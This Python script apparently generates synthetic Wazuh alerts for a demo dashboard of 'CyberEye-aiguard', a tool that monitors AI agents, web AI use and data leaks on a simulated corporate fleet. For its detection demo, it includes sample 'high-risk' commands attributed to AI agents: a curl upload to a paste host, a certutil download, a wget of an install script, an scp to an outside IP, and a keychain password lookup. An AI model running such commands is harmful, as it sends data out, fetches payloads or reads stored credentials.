#!/usr/bin/env python3
"""Sinh dữ liệu MẪU cho dashboard CyberEye-aiguard (giống backfill.py: in NDJSON cho API _bulk).

  python3 seed_demo.py [số ngày=14] [số máy=40] > aiguard-bulk.ndjson
  curl -sk -u admin:$PASS -H 'Content-Type: application/x-ndjson' \\
       -XPOST https://<indexer>:9200/_bulk --data-binary @aiguard-bulk.ndjson | head -c 300

- Mỗi bản ghi là một cảnh báo Wazuh hoàn chỉnh (rule.id/level/description/groups lấy từ cybereye_aiguard_rules.xml),
  data.aiguard.* đúng lược đồ agent aiguard; index wazuh-alerts-4.x-YYYY.MM.DD theo ngày UTC.
- Hostname/người dùng là giả lập (PC-DEV-xxx, PC-IT-xxx, PC-ADMIN-xxx, KT-PCxx, SRV-xx) — chỉ dùng cho môi trường mô phỏng.
- Tất cả bản ghi gắn data.aiguard.demo=true → xoá được bằng _delete_by_query.
"""
import json, os, random, re, sys, datetime as dt, hashlib, ntpath, posixpath

UTC = dt.timezone.utc
HERE = os.path.dirname(os.path.abspath(__file__))
random.seed(95)

# ---------- đọc rule để lấy level / mô tả / nhóm ----------
RULES = {}
xml = open(os.path.join(HERE, 'cybereye_aiguard_rules.xml'), encoding='utf-8').read()
for gm in re.finditer(r'<group name="([^"]*)">(.*?)\n</group>', xml, re.S):
    parent = [g for g in gm.group(1).split(',') if g]
    for rm in re.finditer(r'<rule id="(\d+)" level="(\d+)"[^>]*>(.*?)</rule>', gm.group(2), re.S):
        body = rm.group(3)
        desc = re.search(r'<description>(.*?)</description>', body, re.S).group(1)
        extra = re.search(r'<group>(.*?)</group>', body)
        mitre = re.findall(r'<id>(T[\d.]+)</id>', body)
        RULES[rm.group(1)] = (int(rm.group(2)), desc, parent + [g for g in (extra.group(1) if extra else '').split(',') if g], mitre)


def render(desc, ev):
    def get(path):
        cur = {'aiguard': ev}
        for k in path.split('.'):
            cur = cur.get(k, {}) if isinstance(cur, dict) else {}
        return '' if cur == {} else str(cur)
    return re.sub(r'\$\(([\w.]+)\)', lambda m: get(m.group(1)), desc)


def rule_for(ev):
    t, v = ev['event_type'], ev.get('verdict')
    if t == 'ai_process':
        if ev.get('action') == 'kill':
            return '100304' if ev.get('result') == 'done' else '100305'
        return {'allowed': '100301', 'unlisted': '100302', 'denied': '100303'}[v]
    if t == 'ai_child_exec':
        return '100311' if ev.get('risk') == 'high' else '100310'
    if t == 'ai_network':
        tid = ev['tool']['id']
        if tid == 'web-ai':
            return '100321'
        if tid == 'unknown-ai-client':
            return '100322'
        return {'allowed': '100320', 'denied': '100323', 'unlisted': '100324'}[v]
    if t == 'ai_inventory':
        return '100331' if v == 'denied' else '100330'
    if t == 'ai_data_access':
        if ev.get('result') in ('done', 'failed'):
            return '100392' if ev['result'] == 'done' else '100393'
        return '100391' if ev['data'].get('level') in ('TỐI MẬT', 'TUYỆT MẬT') else '100390'
    if t == 'data_classified':
        if ev['data']['inside_protected']:
            return '100395'
        return '100397' if ev['data']['level'] in ('TỐI MẬT', 'TUYỆT MẬT') else '100396'
    if t == 'data_scan':
        return '100398'
    if t == 'gateway_request':
        if v == 'block':
            if ev.get('result') != 'dlp':
                return '100405'
            return '100404' if ev['dlp'].get('top_level') in ('TỐI MẬT', 'TUYỆT MẬT') else '100403'
        return {'alert': '100401', 'redact': '100402', 'allow': '100400'}[v]
    if t == 'gateway_auth_failed':
        return '100406'
    if t == 'gateway_usage':
        return '100409'
    if t == 'policy':
        return {'loaded': '100340', 'signature_invalid': '100341', 'load_error': '100342'}[ev['policy']['status']]
    if t == 'agent_health':
        return '100351' if ev.get('risk') == 'medium' else '100350'


# ---------- đội máy giả lập ----------
TOOLS = {  # id: (tên, hãng, nhóm, exe theo OS)
    'claude-code': ('Claude Code', 'Anthropic', 'cli-agent', {'windows': r'C:\Users\{u}\.local\bin\claude.exe', 'darwin': '/Users/{u}/.local/share/claude/versions/2.1.337', 'linux': '/home/{u}/.local/share/claude/versions/2.1.337'}),
    'codex-cli': ('OpenAI Codex CLI', 'OpenAI', 'cli-agent', {'windows': r'C:\Users\{u}\AppData\Roaming\npm\node_modules\@openai\codex\bin\codex.exe', 'darwin': '/opt/homebrew/bin/codex', 'linux': '/usr/local/bin/codex'}),
    'gemini-cli': ('Gemini CLI', 'Google', 'cli-agent', {'windows': r'C:\Program Files\nodejs\node.exe', 'darwin': '/opt/homebrew/bin/node', 'linux': '/usr/bin/node'}),
    'opencode': ('OpenCode', 'SST', 'cli-agent', {'windows': r'C:\Users\{u}\.opencode\bin\opencode.exe', 'darwin': '/opt/homebrew/bin/opencode', 'linux': '/home/{u}/.opencode/bin/opencode'}),
    'aider': ('Aider', 'Aider', 'cli-agent', {'windows': r'C:\Users\{u}\.local\bin\aider.exe', 'darwin': '/Users/{u}/.local/bin/aider', 'linux': '/home/{u}/.local/bin/aider'}),
    'claude-desktop': ('Claude Desktop', 'Anthropic', 'desktop-app', {'windows': r'C:\Users\{u}\AppData\Local\AnthropicClaude\app-0.14.1\claude.exe', 'darwin': '/Applications/Claude.app/Contents/MacOS/Claude', 'linux': ''}),
    'chatgpt-desktop': ('ChatGPT Desktop', 'OpenAI', 'desktop-app', {'windows': r'C:\Program Files\WindowsApps\OpenAI.ChatGPT-Desktop_1.2025\app\ChatGPT.exe', 'darwin': '/Applications/ChatGPT.app/Contents/MacOS/ChatGPT', 'linux': ''}),
    'cursor': ('Cursor IDE', 'Anysphere', 'ide-agent', {'windows': r'C:\Users\{u}\AppData\Local\Programs\cursor\Cursor.exe', 'darwin': '/Applications/Cursor.app/Contents/MacOS/Cursor', 'linux': '/opt/cursor/cursor'}),
    'ollama': ('Ollama', 'Ollama', 'local-llm', {'windows': r'C:\Users\{u}\AppData\Local\Programs\Ollama\ollama.exe', 'darwin': '/Applications/Ollama.app/Contents/Resources/ollama', 'linux': '/usr/local/bin/ollama'}),
}
DENIED = {'claude-code', 'codex-cli', 'gemini-cli', 'opencode', 'aider'}
ALLOWED = {'ollama'}
DOMAIN = {'claude-code': 'api.anthropic.com', 'claude-desktop': 'claude.ai', 'codex-cli': 'api.openai.com', 'chatgpt-desktop': 'chatgpt.com',
          'gemini-cli': 'cloudcode-pa.googleapis.com', 'opencode': 'opencode.ai', 'aider': 'api.openai.com', 'cursor': 'api2.cursor.sh'}
VENDOR = {'api.anthropic.com': 'Anthropic', 'claude.ai': 'Anthropic', 'api.openai.com': 'OpenAI', 'chatgpt.com': 'OpenAI',
          'cloudcode-pa.googleapis.com': 'Google', 'gemini.google.com': 'Google', 'opencode.ai': 'OpenCode', 'api2.cursor.sh': 'Cursor',
          'chat.deepseek.com': 'DeepSeek', 'api.deepseek.com': 'DeepSeek', 'openrouter.ai': 'OpenRouter'}
NAMES = ['an', 'binh', 'chi', 'dung', 'giang', 'ha', 'hai', 'hieu', 'hoa', 'hung', 'huong', 'khanh', 'lan', 'linh', 'long', 'mai',
         'minh', 'nam', 'nga', 'ngoc', 'phong', 'phuong', 'quang', 'son', 'tam', 'thao', 'thu', 'trang', 'tuan', 'vy']

# nhóm: (tiền tố, chế độ, hồ sơ, OS có thể, công cụ hay dùng {id: xác suất/ngày}, xác suất dùng web AI)
GROUPS = [
    ('PC-DEV-', 'audit', 'phong-phat-trien', ['darwin', 'linux', 'windows'],
     {'claude-code': .8, 'codex-cli': .35, 'cursor': .5, 'opencode': .15, 'gemini-cli': .2, 'ollama': .3, 'aider': .05}, .4),
    ('PC-IT-', 'audit', '', ['windows', 'linux', 'windows'],
     {'opencode': .35, 'claude-code': .25, 'gemini-cli': .15, 'chatgpt-desktop': .2, 'ollama': .1}, .5),
    ('PC-ADMIN-', 'restricted', 'ke-toan-hanh-chinh', ['windows'],
     {'chatgpt-desktop': .25, 'claude-desktop': .15, 'claude-code': .04}, .6),
    ('KT-PC', 'restricted', 'ke-toan-hanh-chinh', ['windows'], {'chatgpt-desktop': .15, 'codex-cli': .02}, .45),
    ('SRV-', 'strict', 'may-chu', ['linux'], {'claude-code': .03, 'ollama': .05}, 0),
]
WEIGHTS = [12, 8, 8, 7, 5]


def fleet(n):
    hosts = []
    for gi, w in enumerate(WEIGHTS):
        pre, mode, prof, oses, tools, web = GROUPS[gi]
        for k in range(max(1, round(n * w / sum(WEIGHTS)))):
            os_ = random.choice(oses)
            name = f'{pre}{k + 1:03d}' if not pre.endswith('PC') else f'{pre}{k + 1:02d}'
            if pre == 'SRV-':
                name = random.choice(['SRV-WEB', 'SRV-APP', 'SRV-DB', 'SRV-GIT', 'SRV-CI']) + f'{k + 1:02d}'
            user = 'root' if pre == 'SRV-' else random.choice(NAMES) + ('.' + random.choice(NAMES) if random.random() < .3 else '')
            installed = {t for t in tools if random.random() < .9} | ({'claude-code'} if pre == 'PC-DEV-' else set())
            docs = []
            if random.random() < .6:
                home = {'windows': f'C:/Users/{user.replace(".", "")}', 'darwin': f'/Users/{user}', 'linux': f'/home/{user}' if user != 'root' else '/srv'}[os_]
                prot = 'D:/HoSoMat' if os_ == 'windows' else (home + '/Documents/Mat' if user != 'root' else '/srv/mat')
                for _ in range(random.randint(1, 4)):
                    lv = random.choices(['MẬT', 'TỐI MẬT', 'TUYỆT MẬT', 'NHÃN', 'TỪ KHOÁ'], [50, 20, 4, 15, 11])[0]
                    mk = {'MẬT': 'Dấu MẬT', 'TỐI MẬT': 'Dấu TỐI MẬT', 'TUYỆT MẬT': 'Dấu TUYỆT MẬT', 'NHÃN': 'nhãn: Confidential', 'TỪ KHOÁ': 'Tài liệu nội bộ'}[lv]
                    fname = random.choice(['KeHoach-2027', 'BaoCao-QuyIV', 'BangLuong-T11', 'HopDong-DoiTac', 'PhuongAn-NhanSu', 'CongVan-152']) + random.choice(['.docx', '.xlsx', '.pdf'])
                    inside = random.random() < .7
                    folder = prot if inside else home + random.choice(['/Downloads', '/Desktop', '/Documents'])
                    docs.append({'path': folder + '/' + fname, 'level': lv, 'marker': mk, 'inside_protected': inside})
            hosts.append(dict(docs=docs, host=name, os=os_, mode=mode, profile=prof, user=user, tools=tools, web=web, installed=installed,
                              agent_id=f'{100 + len(hosts):03d}', ip=f'10.20.{gi + 1}.{10 + k}'))
    return hosts


def verdict(h, tid):
    if h['profile'] == 'phong-phat-trien' and tid in ('claude-code', 'codex-cli'):
        return 'allowed'
    if tid in ALLOWED:
        return 'allowed'
    return 'denied' if tid in DENIED else 'unlisted'


def action(mode, v):
    if v == 'allowed':
        return 'log'
    if v == 'denied':
        return 'alert' if mode == 'audit' else 'kill'
    return 'kill' if mode == 'strict' else 'alert'


def exe_of(h, tid):
    u = h['user'] if h['os'] != 'windows' else h['user'].replace('.', '')
    return TOOLS[tid][3][h['os']].replace('{u}', u)


def base(h, etype):
    return {'product': 'cybereye-aiguard', 'version': '0.1.0', 'event_type': etype, 'host': h['host'], 'os': h['os'],
            'mode': h['mode'], **({'profile': h['profile']} if h['profile'] else {}), 'policy_version': '2026.12.06-1', 'demo': True}


def tool_ref(tid):
    n, v, c, _ = TOOLS[tid]
    return {'id': tid, 'name': n, 'vendor': v, 'category': c}


def proc(h, tid, pid):
    exe = exe_of(h, tid)
    name = os.path.basename(exe.replace('\\', '/')) or TOOLS[tid][0]
    shell = {'windows': 'pwsh.exe < WindowsTerminal.exe < explorer.exe', 'darwin': 'zsh < login < Terminal < launchd', 'linux': 'bash < sshd < systemd'}[h['os']]
    if TOOLS[tid][2] in ('desktop-app', 'ide-agent', 'local-llm'):
        shell = {'windows': 'explorer.exe', 'darwin': 'launchd', 'linux': 'systemd'}[h['os']]
    cmd = {'claude-code': 'claude', 'codex-cli': 'codex exec', 'gemini-cli': 'node /usr/local/bin/gemini', 'opencode': 'opencode', 'aider': 'aider --model'}.get(tid, exe)
    return {'pid': pid, 'name': name, 'exe': exe, 'cmdline': cmd, 'user': h['user'] if h['os'] != 'windows' else 'CORP\\' + h['user'],
            'sha256': hashlib.sha256((tid + h['os']).encode()).hexdigest(), 'chain': shell}


def msg(ev):
    t, n = ev['event_type'], ev.get('tool', {}).get('name', '')
    if t == 'ai_process':
        m = {'allowed': f'{n} đang chạy — được phép theo chính sách', 'denied': f'{n} nằm trong danh sách cấm',
             'unlisted': f'{n} chưa được phân loại trong chính sách'}[ev['verdict']]
        return m + (' — đã kết thúc tiến trình' if ev.get('result') == 'done' else '')
    if t == 'ai_child_exec':
        return f"{n} thực thi {ev['process']['name']}"
    if t == 'ai_network':
        return f"{ev['process']['name']} kết nối tới {ev['network']['domain']}"
    if t == 'ai_inventory':
        return f"Phát hiện {n} đã cài đặt tại {ev['inventory']['path']}"
    return 'CyberEye-aiguard'


def alert(h, ts, ev):
    ev.setdefault('message', msg(ev))
    rid = rule_for(ev)
    level, desc, groups, mitre = RULES[rid]
    r = {'level': level, 'description': render(desc, ev), 'id': rid, 'firedtimes': random.randint(1, 40), 'mail': level >= 12, 'groups': groups}
    if mitre:
        r['mitre'] = {'id': mitre}
    loc = '/var/log/cybereye-aiguard-gateway/events.json' if ev['event_type'].startswith('gateway') else {'windows': r'C:\ProgramData\VNCyberEye\aiguard\events.json', 'darwin': '/Library/Logs/VNCyberEye/aiguard-events.json', 'linux': '/var/log/vncybereye-aiguard/events.json'}[h['os']]
    full = {'timestamp': ts.astimezone(dt.timezone(dt.timedelta(hours=7))).isoformat(), 'aiguard': {k: v for k, v in ev.items() if k != 'demo'}}
    return {'timestamp': ts.strftime('%Y-%m-%dT%H:%M:%S.') + f'{ts.microsecond // 1000:03d}+0000',
            'rule': r, 'agent': {'id': h['agent_id'], 'name': h['host'], 'ip': h['ip']}, 'manager': {'name': 'wazuh.manager'},
            'id': f'{int(ts.timestamp())}.{random.randint(100000, 999999)}', 'decoder': {'name': 'json'},
            'full_log': json.dumps(full, ensure_ascii=False), 'data': {'aiguard': ev}, 'location': loc}


def gw_base(etype):
    return {'product': 'cybereye-aiguard', 'version': '0.1.0', 'event_type': etype, 'host': 'SRV-AIGW01', 'os': 'linux', 'demo': True}


GW_BLOCK = [  # (luật, loại, độ mật, ở đâu)
    ('Dấu MẬT', 'marker', 'MẬT', 'text'), ('Dấu TỐI MẬT', 'marker', 'TỐI MẬT', 'attachment'), ('Độ mật: Mật', 'marker', 'MẬT', 'attachment'),
    ('Trích đoạn tài liệu mật: KeHoach-2027.docx', 'fingerprint', 'TỐI MẬT', 'text'), ('Trích đoạn tài liệu mật: BangLuong-T11.xlsx', 'fingerprint', 'MẬT', 'text'),
    ('Nhãn: Confidential', 'label', 'NHÃN', 'attachment'), ('Khoá riêng tư', 'pattern', '', 'text'), ('Mật danh dự án', 'pattern', '', 'text'),
    ('Chỉ dẫn phạm vi lưu hành', 'marker', 'MẬT', 'attachment')]
GW_REDACT = ['Mật khẩu trong cấu hình', 'Khoá API AI', 'Chuỗi kết nối CSDL', 'Số điện thoại VN', 'Số CCCD', 'Token GitHub/GitLab', 'Khoá AWS', 'JWT']


def work_time(day, weekend):
    if weekend and random.random() < .7:
        return None
    hour = random.choice([8, 9, 9, 10, 10, 11, 13, 14, 14, 15, 16, 17, 19, 21])
    return day + dt.timedelta(hours=hour - 7, minutes=random.randint(0, 59), seconds=random.randint(0, 59), microseconds=random.randint(0, 999999))


def main():
    days = int(sys.argv[1]) if len(sys.argv) > 1 else 14
    n = int(sys.argv[2]) if len(sys.argv) > 2 else 40
    hosts = fleet(n)
    now = dt.datetime.now(UTC)
    today = now.replace(hour=0, minute=0, second=0, microsecond=0)
    out, total = sys.stdout, 0

    def emit(h, ts, ev):
        nonlocal total
        if ts is None or ts > now:
            return
        a = alert(h, ts, ev)
        out.write(json.dumps({'index': {'_index': 'wazuh-alerts-4.x-' + ts.strftime('%Y.%m.%d')}}) + '\n')
        out.write(json.dumps(a, ensure_ascii=False) + '\n')
        total += 1

    gw_host = {'host': 'SRV-AIGW01', 'os': 'linux', 'agent_id': '090', 'ip': '10.10.20.10'}
    gw_users = []
    seen_users = set()
    for h in hosts:
        if h['user'] in seen_users or h['user'] == 'root':
            continue
        if not any(TOOLS[t][2] in ('cli-agent', 'ide-agent') for t in h['tools']) and random.random() < .5:
            continue
        seen_users.add(h['user'])
        dept = 'phong-phat-trien' if h['host'].startswith('PC-DEV') else 'ke-toan-hanh-chinh' if h['host'].startswith(('KT-', 'PC-ADMIN')) else 'cong-nghe-thong-tin'
        provs = random.sample([('anthropic', 'claude-sonnet-5-5'), ('anthropic', 'claude-opus-5-5'), ('openai', 'gpt-5.1'), ('gemini', 'gemini-2.5-pro')], random.randint(1, 2))
        gw_users.append({'user': h['user'], 'dept': dept, 'ip': h['ip'], 'providers': provs})
    tamper_host = random.choice([h for h in hosts if h['host'].startswith('PC-IT-')])
    for d in range(days, -1, -1):
        day = today - dt.timedelta(days=d)
        weekend = day.weekday() >= 5
        for h in hosts:
            # chính sách + heartbeat (6 giờ/lần cho gọn dữ liệu demo)
            if d == days:
                ev = base(h, 'policy'); ev['policy'] = {'status': 'loaded', 'hash': 'a3f1…', 'path': 'shared/aiguard-policy.yml'}
                ev['message'] = f"Đã nạp chính sách AI 2026.12.06-1 (chế độ {h['mode']})"
                emit(h, day + dt.timedelta(hours=1, minutes=random.randint(0, 50)), ev)
            for hh in (0, 6, 12, 18):
                ev = base(h, 'agent_health')
                ev['health'] = {'uptime_seconds': random.randint(3600, 900000), 'policy_hash': 'a3f1…', 'policy_verified': True, 'signatures': 23,
                                'processes': random.randint(180, 420), 'ai_processes': random.randint(0, 6), 'detections': random.randint(0, 50),
                                'kills': 0, 'scan_errors': 0, 'elevated': True}
                ev['message'] = 'CyberEye-aiguard đang hoạt động'
                emit(h, day + dt.timedelta(hours=hh, minutes=random.randint(0, 5)), ev)
            # kiểm kê 1 lần/tuần
            if d % 7 == 0:
                for tid in h['installed']:
                    if TOOLS[tid][3][h['os']] == '':
                        continue
                    ev = base(h, 'ai_inventory'); ev['tool'] = tool_ref(tid); ev['verdict'] = verdict(h, tid)
                    ev['risk'] = 'medium' if ev['verdict'] == 'denied' else 'low'
                    x = exe_of(h, tid)
                    ev['inventory'] = {'path': (ntpath if h['os'] == 'windows' else posixpath).dirname(x), 'user': h['user']}
                    emit(h, day + dt.timedelta(hours=2, minutes=random.randint(0, 59)), ev)
            # dùng công cụ AI
            for tid, p in h['tools'].items():
                if TOOLS[tid][3][h['os']] == '' or random.random() > p:
                    continue
                for _ in range(random.randint(1, 3 if TOOLS[tid][2] == 'cli-agent' else 1)):
                    ts = work_time(day, weekend)
                    if ts is None:
                        continue
                    v = verdict(h, tid); a = action(h['mode'], v); pid = random.randint(2000, 60000)
                    ev = base(h, 'ai_process'); ev.update(tool=tool_ref(tid), verdict=v, action=a,
                                                          risk={'allowed': 'low', 'denied': 'high', 'unlisted': 'medium'}[v], process=proc(h, tid, pid))
                    if a == 'kill':
                        ev['result'] = 'done' if random.random() > .03 else 'failed'
                    emit(h, ts, ev)
                    if a == 'kill':
                        continue
                    if tid in DOMAIN:
                        ne = base(h, 'ai_network'); ne.update(tool=tool_ref(tid), verdict=v, action='log',
                                                               risk={'allowed': 'low', 'denied': 'high', 'unlisted': 'medium'}[v])
                        ne['process'] = {k: ev['process'][k] for k in ('pid', 'name', 'exe', 'user')}
                        dom = DOMAIN[tid]
                        ne['network'] = {'remote_ip': f'160.79.104.{random.randint(1, 250)}', 'remote_port': 443, 'domain': dom, 'vendor': VENDOR[dom], 'kind': 'api'}
                        emit(h, ts + dt.timedelta(seconds=random.randint(2, 20)), ne)
                    if TOOLS[tid][2] == 'cli-agent':
                        shells = {'windows': ['pwsh.exe', 'cmd.exe', 'git.exe', 'python.exe'], 'darwin': ['zsh', 'git', 'python3', 'bash'], 'linux': ['bash', 'git', 'python3', 'docker']}[h['os']]
                        risky = {'windows': ['curl.exe', 'certutil.exe', 'scp.exe'], 'darwin': ['curl', 'scp', 'security'], 'linux': ['curl', 'wget', 'scp', 'sudo']}[h['os']]
                        for _ in range(random.randint(1, 5)):
                            hi = random.random() < .025
                            c = random.choice(risky if hi else shells)
                            ce = base(h, 'ai_child_exec'); ce.update(tool=tool_ref(tid), verdict=v, risk='high' if hi else 'low')
                            cmd = {'curl': 'curl -sS -X POST https://paste.example.net/upload -d @***', 'certutil': 'certutil -urlcache -f http://… out.exe',
                                   'scp': 'scp ./build.tar user@203.0.113.7:/tmp/', 'security': 'security find-generic-password -s ***',
                                   'wget': 'wget -q http://…/install.sh', 'sudo': 'sudo systemctl restart nginx'}
                            cn = c.replace('.exe', '')
                            ce['process'] = {'pid': random.randint(2000, 60000), 'name': c, 'exe': '', 'user': ev['process']['user'],
                                             'cmdline': cmd.get(cn, c + ' …'), 'chain': f"{ev['process']['name']} < {ev['process']['chain']}"}
                            ce['parent'] = {'pid': pid, 'name': ev['process']['name'], 'exe': ev['process']['exe']}
                            emit(h, ts + dt.timedelta(minutes=random.randint(0, 50), seconds=random.randint(0, 59)), ce)
            # web AI
            if random.random() < h['web']:
                for _ in range(random.randint(1, 4)):
                    ts = work_time(day, weekend)
                    if ts is None:
                        continue
                    dom = random.choice(['chatgpt.com', 'chatgpt.com', 'gemini.google.com', 'claude.ai', 'chat.deepseek.com'])
                    br = {'windows': 'msedge.exe', 'darwin': 'Google Chrome Helper', 'linux': 'chrome'}[h['os']]
                    ne = base(h, 'ai_network'); ne.update(tool={'id': 'web-ai', 'name': 'Dịch vụ AI qua trình duyệt', 'vendor': VENDOR[dom], 'category': 'web'},
                                                           verdict='unlisted', action='log', risk='low')
                    ne['process'] = {'pid': random.randint(2000, 60000), 'name': br, 'exe': '', 'user': h['user']}
                    ne['network'] = {'remote_ip': f'104.18.{random.randint(0, 255)}.{random.randint(1, 250)}', 'remote_port': 443, 'domain': dom, 'vendor': VENDOR[dom], 'kind': 'web'}
                    emit(h, ts, ne)
            # ứng dụng lạ gọi API AI (script Python, extension IDE)
            if h['host'].startswith(('PC-DEV-', 'PC-IT-')) and random.random() < .12:
                ts = work_time(day, weekend)
                pn, dom = random.choice([('python3', 'api.openai.com'), ('python.exe', 'api.openai.com'), ('Code Helper (Plugin)', 'api.anthropic.com'),
                                         ('node', 'openrouter.ai'), ('java', 'api.deepseek.com')])
                ne = base(h, 'ai_network'); ne.update(tool={'id': 'unknown-ai-client', 'name': 'Ứng dụng chưa nhận diện gọi API AI', 'vendor': VENDOR[dom], 'category': 'unknown'},
                                                       verdict='unlisted', action='alert', risk='medium')
                ne['process'] = {'pid': random.randint(2000, 60000), 'name': pn, 'exe': '', 'user': h['user'], 'cmdline': pn + ' sync_reports.py', 'chain': 'bash < sshd'}
                ne['network'] = {'remote_ip': f'162.159.{random.randint(0, 255)}.{random.randint(1, 250)}', 'remote_port': 443, 'domain': dom, 'vendor': VENDOR[dom], 'kind': 'api'}
                emit(h, ts, ne)
        # ---- Data Guard: quét tài liệu mật hằng ngày + AI truy cập dữ liệu mật ----
        for h in hosts:
            if d == days or day.weekday() == 0:
                for doc in h['docs']:
                    ev = base(h, 'data_classified'); ev['data'] = dict(doc, owner=h['user'], size=random.randint(30000, 900000),
                                                                      sha256=hashlib.sha256(doc['path'].encode()).hexdigest())
                    ev['risk'] = 'low' if doc['inside_protected'] else ('high' if doc['level'] in ('TỐI MẬT', 'TUYỆT MẬT') else 'medium')
                    ev['message'] = f"Tài liệu {doc['level']} ({doc['marker']}) " + ('trong vùng bảo vệ' if doc['inside_protected'] else 'NGOÀI vùng bảo vệ') + f": {doc['path']}"
                    emit(h, day + dt.timedelta(hours=3, minutes=random.randint(0, 59)), ev)
            ev = base(h, 'data_scan'); n = random.randint(800, 9000)
            ev['scan'] = {'files': n, 'classified': len(h['docs']), 'new': 0, 'unreadable': random.randint(0, 20), 'seconds': random.randint(20, 400)}
            ev['message'] = f"Quét tài liệu mật: {n} file, {len(h['docs'])} tài liệu mật (0 mới)"
            emit(h, day + dt.timedelta(hours=3, minutes=random.randint(0, 59)), ev)
            agents = [t for t in h['tools'] if TOOLS[t][2] == 'cli-agent' and TOOLS[t][3][h['os']]]
            if h['docs'] and agents and random.random() < .05:
                ts = work_time(day, weekend)
                tid = random.choice(agents); doc = random.choice(h['docs']); how = random.choice(['cwd', 'cmdline', 'cmdline', 'open_file'])
                child = {'windows': 'pwsh.exe', 'darwin': 'zsh', 'linux': 'bash'}[h['os']]
                ev = base(h, 'ai_data_access'); ev.update(tool=tool_ref(tid), verdict=verdict(h, tid), risk='high', action='kill',
                                                          result='done' if random.random() > .05 else 'failed')
                path = doc['path'] if how != 'cwd' else (ntpath if h['os'] == 'windows' else posixpath).dirname(doc['path'])
                ev['process'] = {'pid': random.randint(2000, 60000), 'name': child, 'exe': '', 'user': h['user'],
                                 'cmdline': {'cwd': child, 'cmdline': f'cat "{doc["path"]}"', 'open_file': 'python3 summarize.py'}[how],
                                 'chain': f"{os.path.basename(exe_of(h, tid).replace(chr(92), '/'))} < {child}"}
                ev['data'] = {'path': path, 'protected': path, 'level': doc['level'] if how != 'cwd' else '', 'access': how, 'inside_protected': True}
                ev['message'] = f"{TOOLS[tid][0]} truy cập dữ liệu được bảo vệ: {path} — đã kết thúc"
                emit(h, ts, ev)
        # ---- CyberEye-aiguard Gateway: lượt dùng + DLP chặn/che câu hỏi (log của máy gateway) ----
        for u in gw_users:
            if weekend and random.random() < .8:
                continue
            for prov, model in u['providers']:
                reqs = random.randint(5, 260)
                blocked = redacted = alerted = 0
                for _ in range(reqs):
                    r = random.random()
                    if r < .006:
                        rule, kind, lvl, why = random.choice(GW_BLOCK)
                        ts = work_time(day, weekend)
                        ev = gw_base('gateway_request'); ev.update(verdict='block', action='block', result='dlp', risk='high')
                        ev['gateway'] = dict(user=u['user'], department=u['dept'], client_ip=u['ip'], provider=prov, model=model,
                                             prompt_chars=random.randint(800, 90000), attachments=int(kind == 'label' or random.random() < .3))
                        ev['dlp'] = {'rules': rule, 'top_rule': rule, 'top_kind': kind, 'count': random.randint(1, 4),
                                     **({'top_level': lvl} if lvl else {}), 'findings': [{'rule': rule, 'kind': kind, 'action': 'block', 'count': 1, 'where': why}]}
                        ev['message'] = f"CyberEye-aiguard Gateway CHẶN câu hỏi của {u['user']} gửi {prov}: {rule}"
                        emit(gw_host, ts, ev); blocked += 1
                    elif r < .03:
                        rule = random.choice(GW_REDACT)
                        ev = gw_base('gateway_request'); ev.update(verdict='redact', action='redact', risk='medium')
                        ev['gateway'] = dict(user=u['user'], department=u['dept'], client_ip=u['ip'], provider=prov, model=model, prompt_chars=random.randint(200, 40000))
                        ev['dlp'] = {'rules': rule, 'top_rule': rule, 'top_kind': 'pattern', 'count': random.randint(1, 3),
                                     'findings': [{'rule': rule, 'kind': 'pattern', 'action': 'redact', 'count': 1, 'where': 'text'}]}
                        ev['message'] = f"CyberEye-aiguard Gateway đã che dữ liệu trong câu hỏi của {u['user']} gửi {prov}: {rule}"
                        emit(gw_host, work_time(day, weekend), ev); redacted += 1
                    elif r < .045:
                        ev = gw_base('gateway_request'); ev.update(verdict='alert', action='alert', risk='low')
                        ev['gateway'] = dict(user=u['user'], department=u['dept'], client_ip=u['ip'], provider=prov, model=model, prompt_chars=random.randint(200, 20000))
                        ev['dlp'] = {'rules': 'IP nội bộ', 'top_rule': 'IP nội bộ', 'top_kind': 'pattern', 'count': 1,
                                     'findings': [{'rule': 'IP nội bộ', 'kind': 'pattern', 'action': 'alert', 'count': 1, 'where': 'text'}]}
                        ev['message'] = f"CyberEye-aiguard Gateway ghi nhận câu hỏi của {u['user']} gửi {prov} có: IP nội bộ"
                        emit(gw_host, work_time(day, weekend), ev); alerted += 1
                ev = gw_base('gateway_usage')
                ev['gateway'] = dict(user=u['user'], department=u['dept'], provider=prov, model=model, requests=reqs,
                                     blocked=blocked, redacted=redacted, alerted=alerted, bytes_in=reqs * random.randint(20000, 160000))
                ev['message'] = f"CyberEye-aiguard Gateway: {u['user']} gửi {reqs} yêu cầu tới {prov}/{model} ({blocked} bị chặn, {redacted} đã che)"
                emit(gw_host, day + dt.timedelta(hours=11, minutes=random.randint(0, 59)), ev)
        if d == 2:  # dò khoá gateway từ một máy lạ
            ts = day + dt.timedelta(hours=15, minutes=3)
            for i in range(9):
                ev = gw_base('gateway_auth_failed'); ev['risk'] = 'medium'
                ev['gateway'] = {'user': '(không xác định)', 'client_ip': '10.10.40.77', 'provider': 'openai', 'path': '/v1/chat/completions'}
                ev['message'] = 'CyberEye-aiguard Gateway: khoá truy cập không hợp lệ từ 10.10.40.77'
                emit(gw_host, ts + dt.timedelta(seconds=i * 7), ev)

        # một sự cố can thiệp agent 3 ngày trước
        if d == 3:
            ts = day + dt.timedelta(hours=7, minutes=12)
            ev = base(tamper_host, 'policy'); ev['mode'] = 'audit'; ev['risk'] = 'high'
            ev['policy'] = {'status': 'signature_invalid', 'hash': 'ffe0…', 'path': 'shared/aiguard-policy.yml', 'error': 'chữ ký không khớp nội dung chính sách'}
            ev['message'] = 'Chữ ký chính sách AI không hợp lệ — chuyển về chế độ audit'
            emit(tamper_host, ts, ev)
            ev = base(tamper_host, 'agent_health'); ev['risk'] = 'medium'; ev['message'] = 'CyberEye-aiguard dừng hoạt động'
            emit(tamper_host, ts + dt.timedelta(minutes=4), ev)
    print(f'{total} cảnh báo, {len(hosts)} máy, {days + 1} ngày', file=sys.stderr)


if __name__ == '__main__':
    main()
